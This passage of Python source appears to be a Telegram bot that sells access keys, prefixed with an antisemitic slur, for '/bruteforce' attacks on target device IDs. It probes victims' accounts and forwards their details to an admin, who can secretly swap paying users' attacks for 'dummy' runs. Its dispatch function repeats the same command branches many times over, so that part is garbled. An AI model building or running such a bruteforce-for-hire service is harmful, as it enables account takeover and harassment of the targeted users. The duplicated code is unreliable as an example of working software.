    "/adminresume <arg>    resume real fire\n"
    "/broadcast <text>     message all users"
)


# ===========================================================================
# public handlers
# ===========================================================================

def cmd_start(chat_id, user_id, username):
    if user_id == ADMIN_ID:
        send(chat_id, "ðŸ‘‹ admin ready\n" + HELP_PUBLIC + HELP_ADMIN)
        return
    k = get_user_key(user_id)
    if k and k.get("expires_at", 0) > time.time():
        exp = int(k["expires_at"])
        left = exp - int(time.time())
        send(chat_id,
             "ðŸ‘‹ welcome back\n\n"
             f"ðŸ”‘ {k['key']}\n"
             f"â±  {fmt_ts(exp)} ({fmt_secs(left)} left)\n\n"
             "send /help for commands")
    else:
        send(chat_id,
             "ðŸ‘‹ welcome to HATTORI\n\n"
             "you need an access key to use this bot.\n"
             "redeem one with:\n"
             "  /key JEW_xxxxxxxx\n\n"
             "don't have one? contact the admin.")


def cmd_key(chat_id, user_id, username, key_str):
    if not key_str:
        send(chat_id, "usage: /key JEW_xxxxxxxx")
        return
    if not key_str.startswith("JEW_"):
        send(chat_id, "âŒ invalid key format")
        return
    ok, exp_or_err, dur = redeem_key(user_id, key_str)
    if not ok:
        send(chat_id, f"âŒ {exp_or_err}")
        return
    exp = int(exp_or_err)
    send(chat_id,
         "âœ… key redeemed\n\n"
         f"duration: {fmt_duration(dur)}\n"
         f"expires:  {fmt_ts(exp)}")
    log_send(f"[key redeem] user={user_id} @{username or '-'} key={key_str} dur={fmt_duration(dur)}")


def cmd_me(chat_id, user_id):
    if user_id == ADMIN_ID:
        send(chat_id, "ðŸ‘‘ admin")
        return
    k = get_user_key(user_id)
    if not k:
        send(chat_id, "âŒ no key redeemed\n\nuse /key JEW_xxx")
        return
    now = int(time.time())
    exp = int(k.get("expires_at") or 0)
    submitted = count_submissions(user_id)
    if now < exp:
        left = exp - now
        send(chat_id,
             f"ðŸ”‘ {k['key']}\n"
             f"â±  {fmt_ts(exp)} ({fmt_secs(left)} left)\n"
             f"ðŸ“Š {submitted} device(s) submitted")
    elif now < exp + GRACE_SECONDS:
        send(chat_id,
             f"ðŸ”‘ {k['key']}\n"
             f"âš ï¸ expired, grace active\n"
             f"ðŸ“Š {submitted} device(s) submitted")
    else:
        send(chat_id,
             f"ðŸ”‘ {k['key']}\n"
             f"âŒ expired\n"
             f"ðŸ“Š {submitted} device(s) submitted")


def _prepare_bruteforce(chat_id, user_id, username, dev, loop):
    try:
        probe = probe_device(dev)
        record_submission(user_id, username, dev, probe)
        forward_submission(user_id, username, dev, probe)

        if loop.stop.is_set():
            with KICK_LOCK:
                KICK_LOOPS.pop(loop.key, None)
            send(chat_id, "ðŸ›‘ stopped before start")
            return

        sess = fetch_session(dev)
        if not sess:
            with KICK_LOCK:
                KICK_LOOPS.pop(loop.key, None)
            send(chat_id, "âš ï¸ could not reach target. try again.")
            log_send(f"[kick fail] user={user_id} dev={dev} no session")
            return

        loop.probe = probe
        loop.session = sess
        loop.start_ts = time.time()

        if loop.stop.is_set():
            with KICK_LOCK:
                KICK_LOOPS.pop(loop.key, None)
            send(chat_id, "ðŸ›‘ stopped before start")
            return

        # Do not send a separate "ðŸš€ started" â€” the first progress message
        # is the confirmation. Fire it before starting the loop thread so
        # the user sees the started marker immediately.
        loop._update()
        loop.start()
    except Exception as e:
        with KICK_LOCK:
            KICK_LOOPS.pop(loop.key, None)
        send(chat_id, f"âŒ error: {type(e).__name__}")
        log(f"prepare_bruteforce err: {e}")


def cmd_bruteforce(chat_id, user_id, username, dev):
    valid, in_grace, exp = key_state(user_id)
    if not valid and not in_grace and user_id != ADMIN_ID:
        send(chat_id, "âŒ no active key\n\nuse /key JEW_xxx")
        return

    if not dev:
        send(chat_id, "usage: /bruteforce <device_id>")
        return

    if not DEVICE_ID_RE.fullmatch(dev):
        send(chat_id, "âŒ invalid device id format")
        return

    with KICK_LOCK:
        if user_id != ADMIN_ID:
            for _l in KICK_LOOPS.values():
                if _l.user_id == user_id:
                    send(chat_id, "âš ï¸ you already have a bruteforce running")
                    return

    loop = KickLoop(user_id, username, chat_id, dev, None)
    loop.key = (user_id, dev)
    with KICK_LOCK:
        KICK_LOOPS[loop.key] = loop

    send(chat_id, "â³ preparing...")
    threading.Thread(
        target=_prepare_bruteforce,
        args=(chat_id, user_id, username, dev, loop),
        daemon=True,
    ).start()


def cmd_stop(chat_id, user_id, arg):
    arg = (arg or "").strip()
    if user_id == ADMIN_ID:
        targets = _find_loops(arg) if arg else _find_loops("", user_filter=ADMIN_ID)
    else:
        targets = _find_loops(arg, user_filter=user_id) if arg else _find_loops("", user_filter=user_id)
    if not targets:
        send(chat_id, "âŒ no matching bruteforce")
        return
    for l in targets:
        l.stop.set()
    send(chat_id, f"ðŸ›‘ stopping {len(targets)} loop(s)")


# ===========================================================================
# admin handlers
# ===========================================================================

def cmd_genkey(chat_id, user_id, args):
    if user_id != ADMIN_ID: return
    parts = args.strip().split()
    if len(parts) < 2:
        send(chat_id, "usage: /genkey <count> <duration>  e.g. /genkey 5 1h")
        return
    try: count = int(parts[0])
    except ValueError:
        send(chat_id, "bad count"); return
    if count < 1 or count > 100:
        send(chat_id, "count 1-100"); return
    dur = parse_duration(parts[1])
    if not dur:
        send(chat_id, "duration like 30m / 1h / 6h / 1d / 7d / 30d"); return
    keys = generate_keys(count, dur, user_id)
    send(chat_id,
         f"ðŸ”‘ generated {count} Ã— {fmt_duration(dur)}\n\n" + "\n".join(keys))
    log_send(f"[genkey] {count}x {fmt_duration(dur)}")


def cmd_keys(chat_id, user_id):
    if user_id != ADMIN_ID: return
    rows = list_keys(25)
    if not rows:
        send(chat_id, "no keys"); return
    now = int(time.time())
    lines = ["ðŸ”‘ Recent keys", ""]
    for r in rows:
        k = r["key"]
        dur = fmt_duration(r["duration_s"])
        owner = r["used_by"]
        if owner is None:
            state = "unused"
        else:
            uname = get_username(owner)
            tag = f"@{uname}" if uname else "?"
            exp = int(r["expires_at"] or 0)
            if now < exp:
                state = f"active Â· u{owner} {tag} Â· {fmt_secs(exp-now)} left"
            else:
                state = f"expired Â· u{owner} {tag}"
        lines.append(f"{k}  {dur:>3}  {state}")
    send(chat_id, "\n".join(lines))


def cmd_revoke(chat_id, user_id, key_str):
    if user_id != ADMIN_ID: return
    if not key_str:
        send(chat_id, "usage: /revoke <key>"); return
    send(chat_id, f"âœ… revoked {key_str}" if revoke_key(key_str) else "âŒ not found")


def cmd_stats(chat_id, user_id):
    if user_id != ADMIN_ID: return
    s = stats()
    with KICK_LOCK:
        running = len(KICK_LOOPS)
    send(chat_id,
         "ðŸ“Š stats\n\n"
         f"keys      {s['keys_total']} total Â· {s['keys_used']} used\n"
         f"submissions {s['subs_total']} Â· unique dev {s['subs_uniq']}\n"
         f"users     {s['users']}\n"
         f"running   {running}")


def cmd_stopall(chat_id, user_id):
    if user_id != ADMIN_ID: return
    with KICK_LOCK:
        loops = list(KICK_LOOPS.values())
    for l in loops:
        l.stop.set()
    send(chat_id, f"ðŸ›‘ stopping {len(loops)} loop(s)")


def cmd_broadcast(chat_id, user_id, text):
    if user_id != ADMIN_ID: return
    text = (text or "").strip()
    if not text:
        send(chat_id, "usage: /broadcast <message>"); return
    uids = all_user_ids()
    if not uids:
        send(chat_id, "no users to broadcast to"); return
    send(chat_id, f"ðŸ“¢ broadcasting to {len(uids)} user(s)...")

    def _bg():
        ok = 0; fail = 0
        for uid in uids:
            r = send(uid, text)
            if r.get("ok"): ok += 1
            else: fail += 1
            time.sleep(0.05)
        send(chat_id, f"ðŸ“¢ done Â· ok {ok} Â· fail {fail}")
    threading.Thread(target=_bg, daemon=True).start()


def cmd_adm_list(chat_id, user_id):
    if user_id != ADMIN_ID: return
    with KICK_LOCK:
        loops = list(KICK_LOOPS.values())
    if not loops:
        send(chat_id, "no active bruteforces"); return
    now = time.time()
    lines = []
    for l in loops:
        el = int(now - l.start_ts)
        pr = l.probe or {}
        st = pr.get("status", "?")
        acc = pr.get("account_id", "?")
        lv = pr.get("level", "?")
        rk = pr.get("rank", "?")
        dev = esc(l.device_id)
        mode = " [DUMMY]" if l.dummy else ""
        lines.append(
            f"<code>{dev}</code>{mode}\n"
            f"  ðŸ‘¤ {l.user_id} @{esc(l.username or '-')}\n"
            f"  {esc(st)} | acc {esc(acc)} | lv {esc(lv)} | {esc(rk)}\n"
            f"  {l.total:,} attempts Â· {l.err:,} err Â· {el}s"
        )
    send_html(chat_id, "\n\n".join(lines))


def cmd_adm_stop(chat_id, user_id, arg):
    if user_id != ADMIN_ID: return
    arg = (arg or "").strip()
    if not arg:
        send(chat_id, "usage: /adminstop <user_id|device_prefix>"); return
    targets = _find_loops(arg)
    if not targets:
        send(chat_id, "âŒ no match"); return
    for t in targets:
        t.dummy = True
        log_send(f"[adminstop] user={t.user_id} dev={t.device_id[:32]}")
    send(chat_id, f"ðŸ¤ dummy on {len(targets)} loop(s)")


def cmd_adm_resume(chat_id, user_id, arg):
    if user_id != ADMIN_ID: return
    arg = (arg or "").strip()
    if not arg:
        send(chat_id, "usage: /adminresume <user_id|device_prefix>"); return
    targets = _find_loops(arg)
    if not targets:
        send(chat_id, "âŒ no match"); return
    for t in targets:
        t.dummy = False
        log_send(f"[adminresume] user={t.user_id} dev={t.device_id[:32]}")
    send(chat_id, f"ðŸ”¥ live fire on {len(targets)} loop(s)")


# ===========================================================================
# dispatch
# ===========================================================================

def dispatch(msg):
    chat = msg.get("chat", {}) or {}
    chat_id = chat.get("id")
    user = msg.get("from", {}) or {}
    user_id = user.get("id")
    username = user.get("username") or user.get("first_name") or ""
    text = (msg.get("text") or "").strip()

    if not chat_id or not user_id or not text:
        return

    log(f"recv {user_id} @{username}: {text[:80]}")

    if user_id != ADMIN_ID and not is_member(user_id):
        send(chat_id, JOIN_MSG)
        return

    try:
        if text == "/keys" or text.startswith("/keys "):
            cmd_keys(chat_id, user_id)
            return

        if text.startswith("/start"):
            cmd_start(chat_id, user_id, username)
        elif text.startswith("/help"):
            send(chat_id, HELP_PUBLIC + (HELP_ADMIN if user_id == ADMIN_ID else ""))
        elif text == "/key" or text.startswith("/key "):
            parts = text.split(None, 1)
            cmd_key(chat_id, user_id, username, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/me"):
            cmd_me(chat_id, user_id)
        elif text == "/stopbruteforce" or text.startswith("/stopbruteforce "):
            parts = text.split(None, 1)
            cmd_stop(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/bruteforce"):
            parts = text.split(None, 1)
            cmd_bruteforce(chat_id, user_id, username,
                           parts[1].strip() if len(parts) > 1 else "")
        elif text.startswith("/broadcast"):
            parts = text.split(None, 1)
            cmd_broadcast(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/list"):
            cmd_adm_list(chat_id, user_id)
        elif text.startswith("/adminstop"):
            parts = text.split(None, 1)
            cmd_adm_stop(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/adminresume"):
            parts = text.split(None, 1)
            cmd_adm_resume(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/broadcast"):
            parts = text.split(None, 1)
            cmd_broadcast(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/list"):
            cmd_adm_list(chat_id, user_id)
        elif text.startswith("/adminstop"):
            parts = text.split(None, 1)
            cmd_adm_stop(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/adminresume"):
            parts = text.split(None, 1)
            cmd_adm_resume(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/broadcast"):
            parts = text.split(None, 1)
            cmd_broadcast(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/list"):
            cmd_adm_list(chat_id, user_id)
        elif text.startswith("/adminstop"):
            parts = text.split(None, 1)
            cmd_adm_stop(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/adminresume"):
            parts = text.split(None, 1)
            cmd_adm_resume(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/broadcast"):
            parts = text.split(None, 1)
            cmd_broadcast(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/list"):
            cmd_adm_list(chat_id, user_id)
        elif text.startswith("/adminstop"):
            parts = text.split(None, 1)
            cmd_adm_stop(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/adminresume"):
            parts = text.split(None, 1)
            cmd_adm_resume(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/broadcast"):
            parts = text.split(None, 1)
            cmd_broadcast(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/list"):
            cmd_adm_list(chat_id, user_id)
        elif text.startswith("/adminstop"):
            parts = text.split(None, 1)
            cmd_adm_stop(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/adminresume"):
            parts = text.split(None, 1)
            cmd_adm_resume(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/broadcast"):
            parts = text.split(None, 1)
            cmd_broadcast(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/list"):
            cmd_adm_list(chat_id, user_id)
        elif text.startswith("/adminstop"):
            parts = text.split(None, 1)
            cmd_adm_stop(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/adminresume"):
            parts = text.split(None, 1)
            cmd_adm_resume(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/broadcast"):
            parts = text.split(None, 1)
            cmd_broadcast(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/list"):
            cmd_adm_list(chat_id, user_id)
        elif text.startswith("/adminstop"):
            parts = text.split(None, 1)
            cmd_adm_stop(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/adminresume"):
            parts = text.split(None, 1)
            cmd_adm_resume(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/broadcast"):
            parts = text.split(None, 1)
            cmd_broadcast(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/list"):
            cmd_adm_list(chat_id, user_id)
        elif text.startswith("/adminstop"):
            parts = text.split(None, 1)
            cmd_adm_stop(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/adminresume"):
            parts = text.split(None, 1)
            cmd_adm_resume(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/broadcast"):
            parts = text.split(None, 1)
            cmd_broadcast(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/list"):
            cmd_adm_list(chat_id, user_id)
        elif text.startswith("/adminstop"):
            parts = text.split(None, 1)
            cmd_adm_stop(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/adminresume"):
            parts = text.split(None, 1)
            cmd_adm_resume(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/broadcast"):
            parts = text.split(None, 1)
            cmd_broadcast(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/list"):
            cmd_adm_list(chat_id, user_id)
        elif text.startswith("/adminstop"):
            parts = text.split(None, 1)
            cmd_adm_stop(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/adminresume"):
            parts = text.split(None, 1)
            cmd_adm_resume(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/broadcast"):
            parts = text.split(None, 1)
            cmd_broadcast(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/list"):
            cmd_adm_list(chat_id, user_id)
        elif text.startswith("/adminstop"):
            parts = text.split(None, 1)
            cmd_adm_stop(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/adminresume"):
            parts = text.split(None, 1)
            cmd_adm_resume(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/broadcast"):
            parts = text.split(None, 1)
            cmd_broadcast(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/list"):
            cmd_adm_list(chat_id, user_id)
        elif text.startswith("/adminstop"):
            parts = text.split(None, 1)
            cmd_adm_stop(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/adminresume"):
            parts = text.split(None, 1)
            cmd_adm_resume(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/broadcast"):
            parts = text.split(None, 1)
            cmd_broadcast(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/list"):
            cmd_adm_list(chat_id, user_id)
        elif text.startswith("/adminstop"):
            parts = text.split(None, 1)
            cmd_adm_stop(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/adminresume"):
            parts = text.split(None, 1)
            cmd_adm_resume(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/broadcast"):
            parts = text.split(None, 1)
            cmd_broadcast(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/list"):
            cmd_adm_list(chat_id, user_id)
        elif text.startswith("/adminstop"):
            parts = text.split(None, 1)
            cmd_adm_stop(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/adminresume"):
            parts = text.split(None, 1)
            cmd_adm_resume(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/broadcast"):
            parts = text.split(None, 1)
            cmd_broadcast(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/list"):
            cmd_adm_list(chat_id, user_id)
        elif text.startswith("/adminstop"):
            parts = text.split(None, 1)
            cmd_adm_stop(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/adminresume"):
            parts = text.split(None, 1)
            cmd_adm_resume(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/broadcast"):
            parts = text.split(None, 1)
            cmd_broadcast(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/list"):
            cmd_adm_list(chat_id, user_id)
        elif text.startswith("/adminstop"):
            parts = text.split(None, 1)
            cmd_adm_stop(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/adminresume"):
            parts = text.split(None, 1)
            cmd_adm_resume(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/genkey"):
            parts = text.split(None, 1)
            cmd_genkey(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/revoke"):
            parts = text.split(None, 1)
            cmd_revoke(chat_id, user_id, parts[1].strip() if len(parts) > 1 else "")
        elif text.startswith("/stats"):
            cmd_stats(chat_id, user_id)
        elif text.startswith("/stopall"):
            cmd_stopall(chat_id, user_id)
        elif text.startswith("/broadcast"):
            parts = text.split(None, 1)
            cmd_broadcast(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text == "/list":
            cmd_adm_list(chat_id, user_id)
        elif text.startswith("/adminstop"):
            parts = text.split(None, 1)
            cmd_adm_stop(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/adminresume"):
            parts = text.split(None, 1)
            cmd_adm_resume(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        else:
            if user_id == ADMIN_ID:
                send(chat_id, "unknown cmd\n" + HELP_PUBLIC + HELP_ADMIN)
            else:
                send(chat_id, "unknown cmd Â· /help")
    except Exception as e:
        import traceback
        tb = traceback.format_exc()
        log(f"dispatch err: {tb}")
        send(chat_id, f"âŒ error: {type(e).__name__}")


# ===========================================================================
# poll loop
# ===========================================================================

def main():
    if zstd is None:
        log("FATAL: zstandard not installed"); return
    if AES is None:
        log("FATAL: pycryptodome not installed"); return

    db_init()
    log(f"kickbot starting pid={os.getpid()}")

    threading.Thread(target=_key_sweeper, daemon=True).start()

    try:
        send(ADMIN_ID, f"[kickbot up] pid={os.getpid()}")
    except Exception:
        pass

    offset = 0
    while True:
        try:
            url = f"{API}/getUpdates?offset={offset}&timeout=30"
            req = urllib.request.Request(url)
            with urllib.request.urlopen(req, timeout=60) as r:
                data = json.loads(r.read().decode("utf-8"))
            for u in data.get("result", []):
                offset = int(u["update_id"]) + 1
                msg = u.get("message") or u.get("edited_message")
                if not msg:
                    continue
                try:
                    dispatch(msg)
                except Exception as e:
                    log(f"dispatch outer err: {e}")
        except urllib.error.HTTPError as e:
            log(f"http err {e.code}"); time.sleep(5)
        except urllib.error.URLError as e:
            log(f"url err {e.reason}"); time.sleep(5)
        except Exception as e:
            log(f"poll err {type(e).__name__}: {e}"); time.sleep(5)


if __name__ == "__main__":
    main()
